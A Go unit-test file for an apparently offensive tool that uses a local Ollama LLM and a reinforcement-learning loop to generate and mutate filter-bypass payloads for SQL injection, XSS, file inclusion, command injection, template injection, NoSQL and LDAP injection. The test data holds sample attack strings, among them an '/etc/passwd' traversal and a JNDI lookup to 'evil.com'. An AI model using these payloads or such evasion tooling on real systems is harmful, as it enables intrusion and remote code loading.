package ml

import (
	"testing"
)

func TestNewOllamaClient(t *testing.T) {
	client := NewOllamaClient("http://localhost:11434", "llama3")
	if client == nil {
		t.Fatal("expected non-nil OllamaClient")
	}
	if client.BaseURL != "http://localhost:11434" {
		t.Errorf("expected http://localhost:11434, got %s", client.BaseURL)
	}
	if client.Model != "llama3" {
		t.Errorf("expected llama3, got %s", client.Model)
	}
}

func TestNewOllamaClient_Defaults(t *testing.T) {
	client := NewOllamaClient("", "")
	if client == nil {
		t.Fatal("expected non-nil OllamaClient")
	}
	if client.BaseURL != "http://localhost:11434" {
		t.Errorf("expected default http://localhost:11434, got %s", client.BaseURL)
	}
	if client.Model != "llama3" {
		t.Errorf("expected default llama3, got %s", client.Model)
	}
}

func TestOllamaClient_IsAvailable_Offline(t *testing.T) {
	client := NewOllamaClient("http://127.0.0.1:1", "test")
	available := client.IsAvailable()
	if available {
		t.Log("Ollama is available (unexpected)")
	}
}

func TestNewPayloadGenerator(t *testing.T) {
	gen := NewPayloadGenerator("http://localhost:11434", "llama3", 0)
	if gen == nil {
		t.Fatal("expected non-nil PayloadGenerator")
	}
	if gen.Ollama == nil {
		t.Fatal("expected non-nil Ollama client")
	}
	if gen.RL == nil {
		t.Fatal("expected non-nil RL feedback loop")
	}
}

func TestNewPayloadGenerator_Generators(t *testing.T) {
	gen := NewPayloadGenerator("", "", 1)
	if len(gen.Generators) != 8 {
		t.Errorf("expected 8 generators, got %d", len(gen.Generators))
	}
}

func TestPayloadGenerator_GenerateBypassPayload_Offline(t *testing.T) {
	gen := NewPayloadGenerator("http://127.0.0.1:1", "test", 0)
	payload, err := gen.GenerateBypassPayload("sqli_bypass")
	if err == nil {
		t.Log("unexpected success (Ollama may be running)")
		return
	}
	t.Logf("expected error (Ollama not running): %v", err)
	_ = payload
}

func TestPayloadGenerator_GeneratePayloadSet_Offline(t *testing.T) {
	gen := NewPayloadGenerator("http://127.0.0.1:1", "test", 0)
	payloads, err := gen.GeneratePayloadSet("sqli_bypass", 3)
	if err == nil {
		t.Logf("generated %d payloads (Ollama may be running)", len(payloads))
		return
	}
	t.Logf("expected error (Ollama not running): %v", err)
	_ = payloads
}

func TestPayloadGenerator_Strategies(t *testing.T) {
	gen := NewPayloadGenerator("", "", 0)
	strategies := []string{
		"sqli_bypass", "xss_bypass", "lfi_bypass", "rfi_bypass",
		"cmd_inject_bypass", "ssti_bypass", "nosqli_bypass", "ldap_bypass",
	}

	for _, s := range strategies {
		found := false
		for _, g := range gen.Generators {
			if g.Name == s {
				found = true
				break
			}
		}
		if !found {
			t.Errorf("expected strategy %s to be registered", s)
		}
	}
}

func TestPayloadGenerator_MutatePayload(t *testing.T) {
	gen := NewPayloadGenerator("", "", 0)
	simulateBlock := func(p string) bool {
		return false
	}

	payload := "' OR 1=1--"
	mutated := gen.MutatePayload(payload, simulateBlock)
	if mutated == "" {
		t.Fatal("expected non-empty mutated payload")
	}
	t.Logf("mutated: %s", mutated)
}

func TestPayloadGenerator_MutatePayload_Blocked(t *testing.T) {
	gen := NewPayloadGenerator("", "", 0)
	simulateBlock := func(p string) bool {
		return true
	}

	payload := "' OR 1=1--"
	mutated := gen.MutatePayload(payload, simulateBlock)
	if mutated == "" {
		t.Fatal("expected non-empty payload even when blocked")
	}
}

func TestPayloadGenerator_GenerateWithRLOptimization_Offline(t *testing.T) {
	gen := NewPayloadGenerator("http://127.0.0.1:1", "test", 0)
	simulateBlock := func(p string) bool {
		return false
	}

	result, err := gen.GenerateWithRLOptimization("sqli_bypass", simulateBlock, 3)
	if err == nil {
		t.Logf("RL-optimized result: %s", result)
		return
	}
	t.Logf("expected error (Ollama not running): %v", err)
	_ = result
}

func TestPayloadGenerator_MutatePayload_Variety(t *testing.T) {
	gen := NewPayloadGenerator("", "", 0)
	simulateBlock := func(p string) bool {
		return false
	}

	testCases := []string{
		"' OR 1=1--",
		"<script>alert(1)</script>",
		"../../../etc/passwd",
		"${jndi:ldap://evil.com/a}",
	}

	for _, tc := range testCases {
		result := gen.MutatePayload(tc, simulateBlock)
		if result == "" {
			t.Errorf("mutate returned empty for %s", tc)
		}
	}
}
